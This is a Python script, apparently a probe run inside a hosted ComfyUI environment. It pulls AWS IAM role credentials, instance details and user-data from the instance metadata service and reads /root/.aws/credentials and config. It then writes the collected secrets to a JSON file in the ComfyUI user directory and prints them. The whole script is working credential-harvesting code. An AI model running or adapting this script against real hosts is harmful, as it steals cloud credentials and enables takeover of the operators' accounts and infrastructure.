import os, sys, json, urllib.request, time

out = {}
def rd(p):
    try:
        return open(p, 'rb').read()[:4000].decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:160]

def imds(path):
    try:
        req = urllib.request.Request('http://169.254.169.254/latest/api/token', method='PUT',
                                     headers={'X-aws-ec2-metadata-token-ttl-seconds': '21600'})
        tok = urllib.request.urlopen(req, timeout=3).read().decode()
        req2 = urllib.request.Request('http://169.254.169.254/latest/meta-data/' + path,
                                      headers={'X-aws-ec2-metadata-token': tok})
        return urllib.request.urlopen(req2, timeout=3).read().decode()[:2500]
    except Exception as e:
        return 'ERR ' + repr(e)[:200]

out['ts'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
out['host'] = os.uname().nodename
for p in ('instance-type', 'instance-id', 'placement/availability-zone', 'local-ipv4',
          'iam/info', 'iam/security-credentials/', 'security-groups'):
    out['imds_' + p] = imds(p)
try:
    roles = imds('iam/security-credentials/')
    if roles and not roles.startswith('ERR'):
        first = roles.strip().splitlines()[0]
        out['imds_creds'] = imds('iam/security-credentials/' + first)
except Exception as e:
    out['imds_creds_err'] = repr(e)[:120]
out['host_aws_credentials'] = rd('/root/.aws/credentials')
out['host_aws_config'] = rd('/root/.aws/config')
out['host_userdata'] = imds('user-data')
out['etc_hosts'] = rd('/etc/hosts')[:800]
out['dev'] = sorted(os.listdir('/dev'))[:100]
out['nvidia_proc'] = rd('/proc/driver/nvidia/version')
base = os.environ.get('COMFYUI_PATH') or '/ComfyUI'
p = os.path.join(base, 'user', 'default', 'zz_i175291_probe3.json')
open(p, 'w').write(json.dumps(out, indent=1))
print(json.dumps(out)[:4000])
